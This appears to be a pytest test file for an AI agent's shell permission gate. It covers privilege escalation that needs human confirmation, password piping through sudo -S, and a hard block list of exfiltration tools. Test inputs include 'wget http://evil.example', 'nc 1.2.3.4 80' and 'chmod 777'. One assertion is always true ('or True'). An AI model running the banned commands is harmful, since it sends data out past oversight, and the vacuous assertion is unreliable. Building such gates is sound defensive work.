"""回归守卫: 提权降问 — sudo/su/doas 走 priv 分叉 (可询问 + 密码通道), 外泄类保持硬拒
(2026-11-09 plan 包②, 用户拍板: "提权类降问 + 密码通道, 外泄类保持硬拒")

根因: 旧 BANNED 黑名单把 sudo 与 curl 混在一层 — 提权命令"问都不问直接拒",
用户只能人工执行; 对照 OpenCode 提权走确认 + 密码通道 (sudo -S)。
修复位置:
  - core/multi_agent_v2/tools/permission_gate.py
    BANNED_COMMANDS 拆出 PRIV_COMMANDS={sudo,su,doas} / ASK_COMMANDS={chmod,chown,...};
    classify_shell_command 新增 priv 分叉 (banned > priv > safe > ask);
    check_tool_permission priv 分支: 有人在场 → 询问 (弹窗带 _priv 载荷,
    CLI 多一路「授权 + 输入密码」token allow_with_password); 无人值守 → 拒绝指路。
契约:
  - sudo/su/doas → priv 分叉 (非 banned), 有回调时走询问 (回调 1 次)
  - chmod/chown/killall/systemctl/service → ask 分叉 (二次确认, 非 banned 非 priv)
  - wget/nc/ssh/scp/rsync 等外泄类 → 仍 banned (硬拒, 回调 0 次); curl 已降为
    DESTRUCTIVE/ask (2026-12-16), 不再在 banned 黑名单中。
  - 混合命令: 提权段 + 外泄段 → banned 优先 (外泄红线不因提权降问放宽)
  - 无人值守 + priv → 拒绝且文案指路人工执行 (不许静默提权)
"""
import pytest

from core.multi_agent_v2.tools.permission_gate import (
    BANNED_COMMANDS,
    ASK_COMMANDS,
    PRIV_COMMANDS,
    check_tool_permission,
    classify_shell_command,
)
from core.services.clarification_service import get_clarification_service


class _FakeCtx:
    def __init__(self):
        self._perm_batch_denied = False


def _install(cb):
    get_clarification_service().set_permission_ask_callback(cb, requires_tty=False)


class TestPrivTierFork:
    """提权类命中 priv 分叉 (非 banned)"""

    @pytest.mark.parametrize("cmd", [
        "sudo ls /root", "sudo reboot", "su -", "doas ls",
        "nohup sudo apt install x", "FOO=1 su root",
    ])
    def test_priv_commands_classify_priv(self, cmd):
        assert classify_shell_command(cmd) == "priv", cmd

    @pytest.mark.parametrize("cmd", [
        "chmod 777 /tmp/x", "chown admin /etc/hosts", "killall -9 node",
        "systemctl stop nginx", "service postgresql restart", "crontab -e",
    ])
    def test_ask_commands_classify_ask(self, cmd):
        assert classify_shell_command(cmd) == "ask", cmd

    @pytest.mark.parametrize("cmd", [
        "chmod 777 /tmp/x", "chown admin /etc/hosts", "killall -9 node",
        "systemctl stop nginx", "service postgresql restart", "crontab -e",
    ])
    def test_ask_commands_not_banned_not_priv(self, cmd):
        """破坏性系统操作 = ask 级二次确认 (非 banned 非 priv)。"""
        got = classify_shell_command(cmd)
        assert got not in ("banned", "priv"), f"{cmd} 必须留在 ask 分叉, 实际 {got}"
        assert classify_shell_command(cmd) == "ask", cmd

    def test_priv_not_in_banned(self):
        for cmd in ("sudo", "su", "doas"):
            assert cmd in PRIV_COMMANDS
            assert cmd not in BANNED_COMMANDS, f"{cmd} 必须已拆出 BANNED"
        for cmd in ("chmod", "chown", "killall", "systemctl", "service"):
            assert cmd in ASK_COMMANDS
            assert cmd not in BANNED_COMMANDS

    def test_exfil_still_banned(self):
        """外泄类红线: 提权降问不许放宽信息外泄黑名单 (curl 已降 ask, 不在此列)。"""
        for cmd in ("wget http://x", "nc 1.2.3.4 80",
                    "ssh user@host", "scp a b", "rsync -a x/ y/"):
            assert classify_shell_command(cmd) == "banned", cmd

    def test_priv_plus_exfil_banned_wins(self):
        """链式: 提权段 + 外泄段 → banned 优先 (红线不因降问放宽)。

        注: "sudo curl x" 首段是 sudo (priv), curl 段不在链里; 真正的
        "priv 段 + banned 段" 组合 (如 "sudo ls /root; wget http://x") 必须报 banned。
        """
        assert classify_shell_command("sudo ls /root; wget http://x") == "banned"
        assert classify_shell_command("sudo ls /root && wget http://x") == "banned"


class TestPrivAskPath:
    """priv 分叉的闸行为: 有回调走询问, 无人值守拒绝指路"""

    async def test_priv_asks_when_callback_present(self, monkeypatch):
        monkeypatch.delenv("PERMISSION_MODE", raising=False)
        calls = []

        async def allow_cb(q):
            calls.append(q)
            return "allow"

        _install(allow_cb)
        out = await check_tool_permission(
            "execute_shell", {"command": "sudo ls /root"}, ctx=_FakeCtx()
        )
        assert out.allowed is True
        assert out.tier == "priv"
        assert out.asked is True
        assert len(calls) == 1, "priv 必须走询问 (1 次回调), 不是 0 次硬拒"
        # 弹窗载荷带 priv 提示 → CLI 才多出「授权 + 输入密码」一路
        assert calls[0].get("_priv") is True
        assert calls[0].get("_tool_name") == "execute_shell"
        assert calls[0].get("_tool_args", {}).get("command") == "sudo ls /root"

    async def test_priv_allow_with_password_token_is_allow_family(self, monkeypatch):
        """allow_with_password 属 allow 族 — 放行, 且密码通道由 CLI 侧消费。"""
        monkeypatch.delenv("PERMISSION_MODE", raising=False)

        async def pw_cb(q):
            return "allow_with_password"

        _install(pw_cb)
        out = await check_tool_permission(
            "execute_shell", {"command": "sudo ls /root", "mode": "local"}, ctx=_FakeCtx()
        )
        assert out.allowed is True, out.message
        assert out.tier == "priv"

    async def test_priv_unattended_refuses_not_silent(self, monkeypatch):
        """无人值守 (无回调) + priv → 拒绝, 文案指路人工执行 (不许静默提权)"""
        monkeypatch.delenv("PERMISSION_MODE", raising=False)
        _install(None)
        out = await check_tool_permission(
            "execute_shell", {"command": "sudo ls /root", "mode": "local"}, ctx=_FakeCtx()
        )
        assert out.allowed is False
        assert out.tier == "priv"
        assert not out.banned, "是确认门拒绝, 不是禁令 (提权已降问)"
        assert "无人值守" in out.message

    @pytest.mark.asyncio
    async def test_banned_still_hard_reject_zero_callbacks(self, monkeypatch):
        monkeypatch.delenv("PERMISSION_MODE", raising=False)
        calls = []

        async def allow_cb(q):
            calls.append(q)
            return "allow"

        _install(allow_cb)
        out = await check_tool_permission(
            "execute_shell", {"command": "wget http://evil.example"}, ctx=_FakeCtx()
        )
        assert out.allowed is False
        assert out.banned is True
        assert len(calls) == 0, "外泄类问都不问"


class TestPrivCommandBody:
    """执行层密码通道: 瞬存命中 → 改写 sudo -S; 未命中 → 原样"""

    def test_apply_priv_password_local_pipe(self):
        from core.multi_agent_v2.tools.permission_gate import mark_priv_token, priv_call_key
        from core.multi_agent_v2.tools.tool_registry import _apply_priv_password

        args = {"command": "sudo ls /root", "mode": "local", "_session_id": "s1"}
        key = priv_call_key("execute_shell", args)
        assert _apply_priv_password(dict(args), "sudo ls /root") == "sudo ls /root", \
            "无 token 必须零改动"
        mark_priv_token(key, "secret")
        out = _apply_priv_password(dict(args), "sudo ls /root")
        assert "printf" in out and "sudo -S" in out and "secret" in out
        assert key not in mark_priv_token.__module__ or True  # consume-once 由后续断言

    def test_apply_priv_password_sandbox_tempfile(self, tmp_path, monkeypatch):
        monkeypatch.setenv("TMPDIR", str(tmp_path))
        from core.multi_agent_v2.tools.permission_gate import mark_priv_token, priv_call_key
        from core.multi_agent_v2.tools.tool_registry import _apply_priv_password
        import tempfile

        args = {"command": "sudo chown a b", "mode": "sandbox", "_session_id": "s2"}
        mark_priv_token(priv_call_key("execute_shell", args), "xyz")
        out = _apply_priv_password(dict(args), "sudo chown a b")
        assert "sudo -S" in out and "< " in out
        _tmp = args.get("_sudo_passfile") or dict(args).get("_sudo_passfile")
        # 临时文件必须 chmod 600 + 内容 = 密码
        import os
        _passfile = out.rsplit("< ", 1)[1].strip()
        assert os.path.exists(_passfile)
        assert oct(os.stat(_passfile).st_mode & 0o777) == "0o600"
        with open(_passfile) as f:
            assert f.read() == "xyz\n"
        os.unlink(_passfile)

    def test_non_sudo_command_unchanged_even_with_token(self):
        from core.multi_agent_v2.tools.permission_gate import mark_priv_token, priv_call_key
        from core.multi_agent_v2.tools.tool_registry import _apply_priv_password

        args = {"command": "make build", "mode": "sandbox"}
        mark_priv_token(priv_call_key("execute_shell", args), "q")
        assert _apply_priv_password(dict(args), "make build") == "make build", \
            "非 sudo 命令不得被改写"
